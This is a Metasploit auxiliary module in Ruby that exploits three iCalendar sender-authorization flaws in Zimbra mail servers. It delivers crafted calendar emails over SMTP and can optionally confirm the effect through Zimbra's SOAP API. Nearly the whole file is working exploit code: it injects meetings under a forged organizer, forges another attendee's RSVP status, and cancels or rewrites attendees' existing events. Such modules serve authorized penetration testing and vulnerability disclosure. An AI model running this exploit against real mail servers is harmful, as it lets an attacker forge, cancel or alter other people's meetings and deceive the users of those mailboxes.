##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'msf/core/exploit/remote/http/zimbra/calendar'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HTTP::Zimbra
  include Msf::Exploit::Remote::SMTPDeliver
  include Msf::Exploit::Remote::HTTP::Zimbra::Calendar
  include Msf::Exploit::Retry
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  ZIMBRA_ACCOUNT_NS = Msf::Exploit::Remote::HTTP::Zimbra::ACCOUNT_NAMESPACE
  ZIMBRA_MAIL_NS = 'urn:zimbraMail'

  # Input-policy bounds; these are not claims about SMTP's protocol limits.
  MAX_ADDRESS_BYTES = 320
  MAX_TEXT_BYTES = 512
  MAX_SEQUENCE = 2_147_483_647
  MAX_REMINDER_MINUTES = 525_600

  # Zimbra uses a reserved folder ID for Trash, independent of the localized folder name.
  # https://github.com/Zimbra/zm-mailbox/blob/develop/common/src/java/com/zimbra/common/mailbox/FolderConstants.java
  TRASH_FOLDER_ID = '3'

  # GetAppointmentResponse uses IcalXmlStrMap's abbreviated SOAP participation states.
  # https://github.com/Zimbra/zm-mailbox/blob/develop/store/src/java/com/zimbra/cs/mailbox/calendar/IcalXmlStrMap.java
  PARTSTAT_CODES = {
    'ACCEPTED' => 'AC',
    'DECLINED' => 'DE',
    'TENTATIVE' => 'TE',
    'NEEDS-ACTION' => 'NE'
  }.freeze

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Zimbra iCalendar Sender Authorization Failures',
        'Description' => %q{
          Zimbra processes iCalendar MIME parts while delivering email. Three
          affected paths fail to bind the message sender to the organizer or
          attendee named inside the component.

          PHANTOM_INJECT sends a fresh REQUEST under an attacker-selected organizer.
          With automatic invitation insertion enabled, this creates a Calendar item
          and optional reminder in the target mailbox. RSVP_FORGE sends a REPLY that
          changes another attendee's participation status in the organizer's event.
          CANCEL_MODIFY sends a current or newer CANCEL to move an attendee's event
          to Trash, or a REQUEST to replace its meeting details.

          All actions use the distinct MAILFROM value as both the RFC sender and SMTP
          envelope sender, so successful Calendar state demonstrates the authorization
          failure without relying on sender spoofing. The module was tested on
          Zimbra 10.1.16, 10.1.21, and 10.1.22. The introduced and fixed releases
          are unknown.
        },
        'Author' => [
          'Crypto-Cat' # Discovery, research, PoC, and module implementation
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-93627'],
          ['CVE', '2026-93628'],
          ['CVE', '2026-93629'],
          ['URL', 'https://www.rapid7.com/blog/post/ve-calendar-forgery-and-stored-xss-in-zimbra-part-2/'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93627.md'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93628.md'],
          ['URL', 'https://github.com/jburgess-r7/zimbra-vulnerability-tracker/blob/main/vulnerabilities/CVE-2026-93629.md']
        ],
        'DefaultOptions' => {
          'RPORT' => 25,
          'MAILFROM' => nil,
          'SUBJECT' => 'Calendar update',
          'AutoCheck' => false
        },
        'Actions' => [
          ['PHANTOM_INJECT', { 'Description' => 'Create a meeting under an attacker-selected organizer' }],
          ['RSVP_FORGE', { 'Description' => 'Forge an attendee response in an existing organizer event' }],
          ['CANCEL_MODIFY', { 'Description' => 'Cancel or replace an existing attendee event' }]
        ],
        'DefaultAction' => 'PHANTOM_INJECT',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [],
          'SideEffects' => [IOC_IN_LOGS, ARTIFACTS_ON_DISK, SCREEN_EFFECTS]
        }
      )
    )

    register_options(
      [
        OptString.new('ORGANIZER', [true, 'Organizer address claimed in the iCalendar component']),
        OptString.new('UID', [false, 'Existing UID for RSVP/CANCEL/REQUEST; a PHANTOM UID is generated when empty']),
        OptString.new('ATTENDEE', [false, 'Attendee address whose status RSVP_FORGE changes']),
        OptEnum.new('PARTSTAT', [false, 'Participation status for RSVP_FORGE', 'DECLINED', PARTSTAT_CODES.keys]),
        OptEnum.new('ICAL_METHOD', [false, 'Existing-item operation for CANCEL_MODIFY', 'CANCEL', %w[CANCEL REQUEST]]),
        OptString.new('START_TIME', [false, 'Replacement start as YYYYMMDDTHHMMSSZ; generated when empty']),
        OptString.new('END_TIME', [false, 'Replacement end as YYYYMMDDTHHMMSSZ; generated when empty']),
        OptString.new('LOCATION', [false, 'Attacker-selected meeting location', '']),
        OptString.new('DESCRIPTION', [false, 'Attacker-selected meeting description', '']),
        OptInt.new('REMINDER_MINUTES', [false, 'PHANTOM reminder lead time in minutes; zero disables it', 5]),
        OptInt.new('SEQUENCE', [false, 'Sequence at least as high as the existing event', 1]),
        OptPort.new('WEB_PORT', [true, 'HTTPS/SOAP port used only for optional verification', 443]),
        OptBool.new('WEB_SSL', [true, 'Use TLS for optional SOAP verification', true]),
        OptString.new('VERIFY_USERNAME', [false, 'Mailbox owner used to verify the Calendar result']),
        OptString.new('VERIFY_PASSWORD', [false, 'Verification mailbox password; validated logins are saved to the active database']),
        OptInt.new('VERIFY_TIMEOUT', [true, 'Seconds to wait for the verified Calendar result', 30])
      ]
    )
    # SMTPDeliver registers a single OptAddress RHOST for the chosen relay.
    deregister_options('RHOSTS')
  end

  def check
    reason = option_error
    return Msf::Exploit::CheckCode::Unknown(reason) if reason

    smtp = probe_smtp
    return check_code_for_smtp(smtp) unless smtp[:status] == :success
    return Msf::Exploit::CheckCode::Unknown('SMTP is reachable, but Zimbra and the vulnerability were not identified') unless verification_configured?

    context = action_context
    verification = prepare_verification(context)
    return check_code_for_verification(verification) unless verification[:status] == :success

    Msf::Exploit::CheckCode::Detected(
      "Zimbra SOAP verified the action prerequisites for #{verification[:account]}#{version_suffix(verification[:version])}; " \
      'controlled SMTP delivery is required to test exploitability'
    )
  end

  def run
    validate_options!
    context = action_context
    verification = verification_configured? ? prepare_verification(context) : nil
    fail_for_verification!(verification, 'verify the action prerequisites') if verification && verification[:status] != :success

    print_action(context)
    response = deliver!(context)
    print_status("SMTP accepted the forged #{context[:method]} message (#{smtp_status(response)})")

    unless verification
      print_warning('Calendar impact was not independently verified; no vulnerability record was created')
      return
    end

    proof = wait_for_calendar_result(context, verification)
    unless proof[:status] == :success
      print_warning("Calendar impact was not verified: #{proof[:reason]}")
      return
    end

    print_good(proof[:reason])
    service = report_ical_service
    report_action_vulnerability(context, proof[:reason], service)
  end

  def send_request_cgi(options = {}, timeout = 20, *_unused)
    # SMTPDeliver owns connect/disconnect; SOAP needs a separate HTTP client.
    options = options.merge('rport' => datastore['WEB_PORT'], 'SSL' => datastore['WEB_SSL'])
    http_client = Msf::Exploit::Remote::HttpClient.instance_method(:connect).bind_call(self, options)
    super(options.merge('client' => http_client), timeout, false)
  ensure
    Msf::Exploit::Remote::HttpClient.instance_method(:disconnect).bind_call(self, http_client) if http_client
  end

  private

  def validate_options!
    reason = option_error
    fail_with(Failure::BadConfig, reason) if reason
  end

  def option_error
    %w[MAILFROM MAILTO ORGANIZER SUBJECT].each do |option|
      reason = single_line_error(datastore[option], option, option == 'SUBJECT' ? MAX_TEXT_BYTES : MAX_ADDRESS_BYTES)
      return reason if reason
    end
    %w[LOCATION DESCRIPTION].each do |option|
      reason = single_line_error(datastore[option], option, MAX_TEXT_BYTES, allow_empty: true)
      return reason if reason
    end

    if %w[RSVP_FORGE CANCEL_MODIFY].include?(action.name)
      reason = single_line_error(datastore['UID'], 'UID', MAX_TEXT_BYTES)
      return reason if reason
    elsif datastore['UID'].present?
      reason = single_line_error(datastore['UID'], 'UID', MAX_TEXT_BYTES)
      return reason if reason
    end

    if action.name == 'RSVP_FORGE'
      reason = single_line_error(datastore['ATTENDEE'], 'ATTENDEE', MAX_ADDRESS_BYTES)
      return reason if reason
      return 'MAILFROM must differ from ATTENDEE to exercise the sender-validation failure' if same_address?('MAILFROM', 'ATTENDEE')
    elsif same_address?('MAILFROM', 'ORGANIZER')
      return 'MAILFROM must differ from ORGANIZER to exercise the sender-validation failure'
    end

    return "SEQUENCE must be between 0 and #{MAX_SEQUENCE}" unless datastore['SEQUENCE'].between?(0, MAX_SEQUENCE)
    return "REMINDER_MINUTES must be between 0 and #{MAX_REMINDER_MINUTES}" unless datastore['REMINDER_MINUTES'].between?(0, MAX_REMINDER_MINUTES)
    return 'VERIFY_TIMEOUT must be between 1 and 120' unless datastore['VERIFY_TIMEOUT'].between?(1, 120)

    start_time = datastore['START_TIME']
    end_time = datastore['END_TIME']
    return 'START_TIME and END_TIME must be supplied together' if start_time.present? != end_time.present?

    if start_time.present?
      return 'START_TIME must use YYYYMMDDTHHMMSSZ' unless parse_timestamp(start_time)
      return 'END_TIME must use YYYYMMDDTHHMMSSZ' unless parse_timestamp(end_time)
      return 'END_TIME must be later than START_TIME' unless parse_timestamp(end_time) > parse_timestamp(start_time)
    end

    return 'VERIFY_USERNAME and VERIFY_PASSWORD must be supplied together' if verification_partial?

    if verification_configured?
      reason = zimbra_login_name_error(datastore['VERIFY_USERNAME'], 'VERIFY_USERNAME')
      return reason if reason
      return 'VERIFY_PASSWORD cannot be represented in XML 1.0' unless zimbra_xml_string(datastore['VERIFY_PASSWORD'])
    end

    nil
  end

  def single_line_error(value, name, maximum, allow_empty: false)
    return "#{name} must not be empty" if value.blank? && !allow_empty
    return if value.blank? && allow_empty

    value = zimbra_xml_string(value)
    return "#{name} cannot be represented as XML-safe UTF-8 text" unless value
    return "#{name} must be a single line" if value.match?(/[\r\n]/)
    return "#{name} must not contain a control character" if value.match?(/[\x00-\x1f\x7f]/)

    if %w[MAILFROM MAILTO ORGANIZER ATTENDEE].include?(name)
      reason = zimbra_account_name_error(value, name)
      return reason if reason
      return "#{name} must be a bare email address" if value.match?(/[<>"(),;:\\]/)
    end
    if %w[MAILFROM MAILTO].include?(name) && (!value.ascii_only? || value != datastore[name])
      return "#{name} must be an ASCII SMTP address"
    end
    return "#{name} must contain at most #{maximum} bytes" if value.bytesize > maximum

    nil
  end

  def same_address?(first, second)
    zimbra_xml_string(datastore[first]).casecmp?(zimbra_xml_string(datastore[second]))
  end

  def parse_timestamp(value)
    return unless value.is_a?(String) && value.match?(/\A\d{8}T\d{6}Z\z/)

    parsed = Time.strptime(value, '%Y%m%dT%H%M%S%z').utc
    parsed if parsed.strftime('%Y%m%dT%H%M%SZ') == value
  rescue ArgumentError
    nil
  end

  def action_context
    now = Time.now.utc
    start_time = datastore['START_TIME'].presence || (now + 7200).strftime('%Y%m%dT%H%M%SZ')
    end_time = datastore['END_TIME'].presence || (now + 10_800).strftime('%Y%m%dT%H%M%SZ')
    method = case action.name
             when 'RSVP_FORGE'
               'REPLY'
             when 'PHANTOM_INJECT'
               'REQUEST'
             else
               datastore['ICAL_METHOD']
             end

    {
      action: action.name,
      method: method,
      uid: action.name == 'PHANTOM_INJECT' ? zimbra_xml_string(datastore['UID']).presence || SecureRandom.uuid : zimbra_xml_string(datastore['UID']),
      recipient: zimbra_xml_string(datastore['MAILTO']),
      sender: zimbra_xml_string(datastore['MAILFROM']),
      organizer: zimbra_xml_string(datastore['ORGANIZER']),
      attendee: zimbra_xml_string(action.name == 'RSVP_FORGE' ? datastore['ATTENDEE'] : datastore['MAILTO']),
      subject: zimbra_xml_string(datastore['SUBJECT']),
      location: zimbra_xml_string(datastore['LOCATION'].to_s),
      description: zimbra_xml_string(datastore['DESCRIPTION'].to_s),
      reminder: datastore['REMINDER_MINUTES'],
      sequence: action.name == 'PHANTOM_INJECT' ? 0 : datastore['SEQUENCE'],
      start_time: start_time,
      end_time: end_time
    }
  end

  def print_action(context)
    print_status("Delivering forged #{context[:method]} for UID #{context[:uid]} to #{context[:recipient]}")
    print_status("RFC and envelope sender: #{context[:sender]}")
    print_status("Claimed organizer: #{context[:organizer]}")
    print_status("Forged attendee: #{context[:attendee]} -> #{datastore['PARTSTAT']}") if context[:action] == 'RSVP_FORGE'
  end

  def build_message(context)
    message = Rex::MIME::Message.new
    message.mime_defaults
    message.from = context[:sender]
    message.to = context[:recipient]
    message.subject = smtp_subject(context)
    message.add_part(
      Rex::Text.encode_base64(text_body(context), "\r\n"),
      'text/plain; charset="utf-8"', 'base64', 'inline'
    )
    message.add_part(
      Rex::Text.encode_base64(calendar_body(context), "\r\n"),
      "text/calendar; method=\"#{context[:method]}\"; charset=\"utf-8\"", 'base64', nil
    )
    message
  end

  def smtp_subject(context)
    return "Cancelled: #{context[:subject]}" if context[:action] == 'CANCEL_MODIFY' && context[:method] == 'CANCEL'
    return "Updated: #{context[:subject]}" if context[:action] == 'CANCEL_MODIFY'

    context[:subject]
  end

  def text_body(context)
    case context[:method]
    when 'CANCEL'
      'This meeting has been cancelled.'
    when 'REPLY'
      'This is an automated calendar reply.'
    else
      'You have been invited to a meeting.'
    end
  end

  def calendar_body(context)
    fields = [
      'BEGIN:VCALENDAR',
      'VERSION:2.0',
      "PRODID:-//#{zimbra_ical_text(Faker::App.name)}//#{Faker::App.version}//EN",
      "METHOD:#{context[:method]}",
      'BEGIN:VEVENT',
      "ORGANIZER:mailto:#{context[:organizer]}",
      attendee_field(context),
      "UID:#{zimbra_ical_text(context[:uid])}",
      "DTSTAMP:#{Time.now.utc.strftime('%Y%m%dT%H%M%SZ')}",
      "SEQUENCE:#{context[:sequence]}",
      "SUMMARY:#{zimbra_ical_text(context[:subject])}",
      "DTSTART:#{context[:start_time]}",
      "DTEND:#{context[:end_time]}"
    ]
    fields << "LOCATION:#{zimbra_ical_text(context[:location])}" if context[:location].present? || modifies_existing?(context)
    fields << "DESCRIPTION:#{zimbra_ical_text(context[:description])}" if context[:description].present? || modifies_existing?(context)
    fields << (context[:method] == 'CANCEL' ? 'STATUS:CANCELLED' : 'STATUS:CONFIRMED')
    fields.concat(alarm_fields(context))
    fields.concat(['END:VEVENT', 'END:VCALENDAR', ''])
    fields.map { |field| zimbra_ical_fold(field) }.join("\r\n")
  end

  def attendee_field(context)
    if context[:action] == 'RSVP_FORGE'
      "ATTENDEE;PARTSTAT=#{datastore['PARTSTAT']}:mailto:#{context[:attendee]}"
    else
      "ATTENDEE;ROLE=REQ-PARTICIPANT;PARTSTAT=NEEDS-ACTION;RSVP=TRUE:mailto:#{context[:attendee]}"
    end
  end

  def modifies_existing?(context)
    context[:action] == 'CANCEL_MODIFY' && context[:method] == 'REQUEST'
  end

  def alarm_fields(context)
    return [] unless context[:action] == 'PHANTOM_INJECT' && context[:reminder].positive?

    ['BEGIN:VALARM', "TRIGGER:-PT#{context[:reminder]}M", 'ACTION:DISPLAY', 'DESCRIPTION:Meeting reminder', 'END:VALARM']
  end

  def deliver!(context)
    begin
      result = send_message(build_message(context).to_s)
    rescue IOError, Rex::SocketError, Errno::ECONNRESET, Errno::EPIPE, Timeout::Error, OpenSSL::SSL::SSLError, Msf::Exploit::Remote::SMTPDeliver::SMTPCommunicationError => e
      elog('SMTP delivery was interrupted', error: e)
    rescue RuntimeError => e
      # SMTPDeliver uses this exact RuntimeError for a rejected SMTP AUTH attempt.
      raise unless e.message == 'Could not authenticate to SMTP server'

      fail_with(Failure::NoAccess, e.message)
    end
    if result.blank?
      fail_with(Failure::Unreachable, "SMTP did not confirm delivery for UID #{context[:uid]}; the message or Calendar change may already exist. " \
        "Inspect #{context[:recipient]} before retrying")
    end
    fail_with(Failure::UnexpectedReply, "SMTP server rejected DATA: #{smtp_status(result)}") unless result.start_with?('250')

    result
  end

  def smtp_status(response)
    response.strip.gsub(/[\r\n]+/, ' ')
  end

  def probe_smtp
    connect
    smtp_banner = banner.to_s
    return { status: :unexpected, reason: 'No SMTP banner was received' } if smtp_banner.empty?
    return { status: :not_smtp, reason: 'The service did not return an SMTP 220 banner' } unless smtp_banner.start_with?('220')

    { status: :success }
  rescue Rex::ConnectionError => e
    { status: :unreachable, reason: e.message }
  ensure
    begin
      disconnect if connected?
    rescue IOError, Rex::SocketError, Errno::ECONNRESET, Errno::EPIPE => e
      vprint_status("SMTP connection closed before QUIT completed: #{e.message}")
    ensure
      # SMTPDeliver sends QUIT before releasing its socket and connection flag.
      Msf::Exploit::Remote::Tcp.instance_method(:disconnect).bind_call(self) if sock
      @connected = false
    end
  end

  def check_code_for_smtp(result)
    return Msf::Exploit::CheckCode::Safe(result[:reason]) if result[:status] == :not_smtp

    Msf::Exploit::CheckCode::Unknown(result[:reason])
  end

  def verification_partial?
    datastore['VERIFY_USERNAME'].present? != datastore['VERIFY_PASSWORD'].present?
  end

  def verification_configured?
    datastore['VERIFY_USERNAME'].present? && datastore['VERIFY_PASSWORD'].present?
  end

  def prepare_verification(context)
    login = zimbra_authenticate(datastore['VERIFY_USERNAME'], datastore['VERIFY_PASSWORD'])
    return login unless login[:status] == :success

    service = report_verification_service
    credential_service = { origin_type: :service, address: rhost, port: datastore['WEB_PORT'], service_name: 'zimbra-soap', protocol: 'tcp' }
    credential_service[:service_id] = service.id if service
    # A successful login remains a validated credential even if a later action prerequisite fails.
    store_valid_credential(
      user: datastore['VERIFY_USERNAME'], private: datastore['VERIFY_PASSWORD'], private_type: :password,
      proof: login[:http_code], service_data: credential_service
    )

    info = zimbra_get_info(login[:token])
    return info unless info[:status] == :success

    report_verification_service(info[:version])

    expected = context[:action] == 'RSVP_FORGE' ? context[:organizer] : context[:recipient]
    unless info[:name].casecmp?(expected)
      return { status: :bad_config, reason: "VERIFY_USERNAME resolves to #{info[:name]}, not #{expected}" }
    end

    if context[:action] == 'PHANTOM_INJECT'
      prefs = zimbra_get_prefs(login[:token])
      return prefs unless prefs[:status] == :success
      return { status: :not_vulnerable, reason: 'The verification mailbox has automatic invitation insertion disabled' } unless prefs[:auto_add]

      before = zimbra_appointment(login[:token], context[:uid])
      return { status: :bad_config, reason: 'The PHANTOM UID already exists in the verification mailbox' } if before[:status] == :success
      return before unless before[:status] == :not_found
    else
      before = zimbra_appointment(login[:token], context[:uid])
      return before unless before[:status] == :success

      reason = existing_event_error(context, before[:appointment])
      return { status: :bad_config, reason: reason } if reason
    end

    login.merge(account: info[:name], version: info[:version], before: before[:appointment])
  end

  def existing_event_error(context, appointment)
    return 'The existing event is already in Trash' if appointment[:folder] == TRASH_FOLDER_ID
    unless appointment[:organizer]&.casecmp?(context[:organizer])
      return "The existing event organizer is #{appointment[:organizer] || 'missing'}"
    end
    return "SEQUENCE #{context[:sequence]} is older than the stored sequence #{appointment[:sequence]}" if context[:sequence] < appointment[:sequence]

    if context[:action] == 'RSVP_FORGE'
      current = appointment[:attendees][context[:attendee].downcase]
      return 'ATTENDEE is not present on the existing organizer event' unless current
      return "ATTENDEE already has #{datastore['PARTSTAT']} status" if current == PARTSTAT_CODES[datastore['PARTSTAT']]
    elsif !appointment[:attendees].key?(context[:recipient].downcase)
      return 'MAILTO is not present as an attendee on the existing event'
    end
    if modifies_existing?(context) && meeting_details_match?(context, appointment) && appointment[:sequence] >= context[:sequence]
      return 'The existing event already has the requested details and sequence'
    end

    nil
  end

  def wait_for_calendar_result(context, verification)
    last = nil
    result = poll_until_truthy(timeout: datastore['VERIFY_TIMEOUT']) do
      appointment = zimbra_appointment(verification[:token], context[:uid])
      if appointment[:status] == :success && verification[:before] && appointment[:appointment][:id] != verification[:before][:id]
        return { status: :unexpected, reason: 'The appointment identity changed while waiting for Calendar state' }
      end

      last = verify_calendar_result(context, appointment)
      last unless %i[not_found unchanged].include?(last[:status])
    end
    result || { status: :timeout, reason: "Timed out waiting for Calendar state (last result: #{last[:reason]})" }
  end

  def verify_calendar_result(context, result)
    return result unless result[:status] == :success

    appointment = result[:appointment]
    case context[:action]
    when 'PHANTOM_INJECT'
      verify_phantom(context, appointment)
    when 'RSVP_FORGE'
      current = appointment[:attendees][context[:attendee].downcase]
      if current == PARTSTAT_CODES[datastore['PARTSTAT']]
        { status: :success, reason: "Verified #{context[:attendee]}'s #{datastore['PARTSTAT']} status in #{context[:organizer]}'s event" }
      else
        { status: :unchanged, reason: "Attendee status is #{current || 'missing'}" }
      end
    when 'CANCEL_MODIFY'
      context[:method] == 'CANCEL' ? verify_cancel(context, appointment) : verify_modify(context, appointment)
    end
  end

  def verify_phantom(context, appointment)
    return { status: :unchanged, reason: "Event folder is #{appointment[:folder]}" } if appointment[:folder] == TRASH_FOLDER_ID
    return { status: :unchanged, reason: 'Organizer did not match' } unless appointment[:organizer]&.casecmp?(context[:organizer])
    return { status: :unchanged, reason: 'Recipient attendee did not match' } unless appointment[:attendees].key?(context[:recipient].downcase)
    return { status: :unchanged, reason: 'Meeting details did not match' } unless meeting_details_match?(context, appointment)
    if context[:reminder].positive? && !appointment[:reminders].include?(context[:reminder])
      return { status: :unchanged, reason: 'Meeting reminder did not match' }
    end

    { status: :success, reason: "Verified forged event #{context[:uid]} under organizer #{context[:organizer]}" }
  end

  def verify_cancel(context, appointment)
    if appointment[:folder] == TRASH_FOLDER_ID
      { status: :success, reason: "Verified event #{context[:uid]} moved to Trash in #{context[:recipient]}" }
    else
      { status: :unchanged, reason: "Event remains in folder #{appointment[:folder]}" }
    end
  end

  def verify_modify(context, appointment)
    unless appointment[:organizer]&.casecmp?(context[:organizer]) && appointment[:attendees].key?(context[:recipient].downcase)
      return { status: :unchanged, reason: 'Modified event organizer or attendee did not match' }
    end
    return { status: :unchanged, reason: 'Modified event details did not match' } unless meeting_details_match?(context, appointment)
    return { status: :unchanged, reason: "Event sequence is #{appointment[:sequence]}" } if appointment[:sequence] < context[:sequence]

    { status: :success, reason: "Verified attacker-selected details on event #{context[:uid]} in #{context[:recipient]}" }
  end

  def meeting_details_match?(context, appointment)
    appointment[:subject] == context[:subject] && appointment[:location] == context[:location] &&
      appointment[:description] == context[:description] && appointment[:start_time] == context[:start_time] &&
      appointment[:end_time] == context[:end_time]
  end

  def report_action_vulnerability(context, proof, service)
    cve, title = case context[:action]
                 when 'PHANTOM_INJECT'
                   ['CVE-2026-93629', 'Zimbra iCalendar Phantom Meeting Injection']
                 when 'RSVP_FORGE'
                   ['CVE-2026-93628', 'Zimbra iCalendar RSVP Status Forgery']
                 else
                   ['CVE-2026-93627', 'Zimbra iCalendar Meeting Cancellation or Modification']
                 end
    report_vuln(host: rhost, name: title, refs: [cve], info: proof, service: service)
  end

  def report_ical_service
    common = { host: rhost, port: rport, proto: 'tcp' }
    tcp_service = common.merge(name: 'tcp', parents: nil)
    report_service(
      common.merge(
        name: 'zimbra-ical',
        info: 'Zimbra iCalendar email processor',
        parents: common.merge(name: 'smtp', parents: tcp_service)
      )
    )
  end

  def zimbra_get_prefs(token)
    result = zimbra_soap_request(
      zimbra_soap_envelope(auth_token: token) { |xml| xml.GetPrefsRequest('xmlns' => ZIMBRA_ACCOUNT_NS) },
      expected_response: 'GetPrefsResponse', namespace: ZIMBRA_ACCOUNT_NS, auth_token: token
    )
    return result unless result[:status] == :success

    values = result[:node].xpath(
      './account:pref[@name="zimbraPrefCalendarAutoAddInvites"]', 'account' => ZIMBRA_ACCOUNT_NS
    ).map(&:text)
    unless values.one? && %w[true false].include?(values.first.downcase)
      return { status: :malformed, reason: 'GetPrefsResponse omitted an unambiguous zimbraPrefCalendarAutoAddInvites value' }
    end

    { status: :success, auto_add: values.first.casecmp?('TRUE') }
  end

  def zimbra_appointment(token, uid)
    result = zimbra_soap_request(
      zimbra_soap_envelope(auth_token: token) do |xml|
        xml.GetAppointmentRequest(
          'xmlns' => ZIMBRA_MAIL_NS,
          'uid' => uid,
          'includeContent' => '1',
          'includeInvites' => '1'
        )
      end,
      expected_response: 'GetAppointmentResponse', namespace: ZIMBRA_MAIL_NS, auth_token: token
    )
    if result[:status] == :soap_fault && %w[mail.NO_SUCH_APPT mail.NO_SUCH_CALITEM mail.NO_SUCH_ITEM].include?(result[:fault_code])
      return { status: :not_found, reason: 'The appointment does not exist' }
    end
    return result unless result[:status] == :success

    parse_appointment(result[:node], uid)
  end

  def parse_appointment(response, uid)
    namespaces = { 'mail' => ZIMBRA_MAIL_NS }
    appointments = response.xpath('./mail:appt', namespaces)
    unless appointments.one? && appointments.first['uid'] == uid
      return { status: :malformed, reason: 'GetAppointmentResponse did not identify the requested UID unambiguously' }
    end

    appointment = appointments.first
    unless %w[id l].all? { |attribute| appointment[attribute]&.match?(/\A[1-9]\d*\z/) }
      return { status: :malformed, reason: 'GetAppointmentResponse omitted a valid item or folder ID' }
    end

    # The module sends no RECURRENCE-ID, so verification uses the series master.
    components = appointment.xpath('./mail:inv/mail:comp', namespaces).reject do |node|
      node['ex'] == '1' || node['ridZ'].present? || node.parent['recurId'].present?
    end
    unless components.any? && components.all? { |node| node['uid'] == uid && node['seq']&.match?(/\A\d+\z/) }
      return { status: :malformed, reason: 'GetAppointmentResponse omitted valid master component identities or sequences' }
    end

    newest_sequence = components.map { |node| node['seq'].to_i }.max
    newest = components.select { |node| node['seq'].to_i == newest_sequence }
    return { status: :malformed, reason: 'GetAppointmentResponse contained ambiguous current components' } unless newest.one?

    component = newest.first
    if %w[or desc s e].any? { |element| component.xpath("./mail:#{element}", namespaces).length > 1 }
      return { status: :malformed, reason: 'GetAppointmentResponse contained duplicate event fields' }
    end

    organizer = component.at_xpath('./mail:or', namespaces)&.[]('a')
    return { status: :malformed, reason: 'GetAppointmentResponse omitted a valid organizer' } if zimbra_account_name_error(organizer, 'organizer')

    attendees = {}
    component.xpath('./mail:at', namespaces).each do |attendee|
      address = attendee['a']
      if zimbra_account_name_error(address, 'attendee') || attendees.key?(address.downcase)
        return { status: :malformed, reason: 'GetAppointmentResponse contained invalid or duplicate attendees' }
      end

      attendees[address.downcase] = attendee['ptst']
    end
    reminders = component.xpath('./mail:alarm[@action="DISPLAY"]/mail:trigger/mail:rel', namespaces).filter_map do |alarm|
      alarm['m'].to_i if alarm['neg'] == '1' && [nil, 'START'].include?(alarm['related']) && alarm['m']&.match?(/\A\d+\z/)
    end
    {
      status: :success,
      appointment: {
        id: appointment['id'],
        folder: appointment['l'],
        sequence: component['seq'].to_i,
        organizer: organizer,
        attendees: attendees,
        subject: component['name'].to_s,
        location: component['loc'].to_s,
        description: component.at_xpath('./mail:desc', namespaces)&.text.to_s,
        start_time: component.at_xpath('./mail:s', namespaces)&.[]('d'),
        end_time: component.at_xpath('./mail:e', namespaces)&.[]('d'),
        reminders: reminders
      }
    }
  end

  def report_verification_service(version = nil)
    common = { host: rhost, port: datastore['WEB_PORT'], proto: 'tcp' }
    tcp = common.merge(name: 'tcp', parents: nil)
    web = datastore['WEB_SSL'] ? common.merge(name: 'https', parents: common.merge(name: 'ssl', parents: tcp)) : common.merge(name: 'http', parents: tcp)
    report_service(common.merge(name: 'zimbra-soap', info: "Zimbra SOAP API#{version_suffix(version)}", resource: { uri: normalize_uri(target_uri.path, 'service', 'soap') }, parents: web))
  end

  def fail_for_verification!(result, operation)
    reason = result[:reason] || result[:status].to_s
    case result[:status]
    when :auth_failed, :authentication_incomplete
      fail_with(Failure::NoAccess, "Unable to #{operation}: #{reason}")
    when :not_found, :not_vulnerable
      fail_with(Failure::NotVulnerable, "Unable to #{operation}: #{reason}")
    when :bad_config
      fail_with(Failure::BadConfig, reason)
    when :unreachable
      fail_with(Failure::Unreachable, "Unable to #{operation}: #{reason}")
    else
      fail_with(Failure::UnexpectedReply, "Unable to #{operation}: #{reason}")
    end
  end

  def check_code_for_verification(result)
    case result[:status]
    when :auth_failed
      Msf::Exploit::CheckCode::Unknown(result[:reason])
    when :not_vulnerable
      Msf::Exploit::CheckCode::Safe(result[:reason])
    else
      Msf::Exploit::CheckCode::Unknown(result[:reason])
    end
  end

  def version_suffix(version)
    version.present? ? " on #{version}" : ''
  end
end
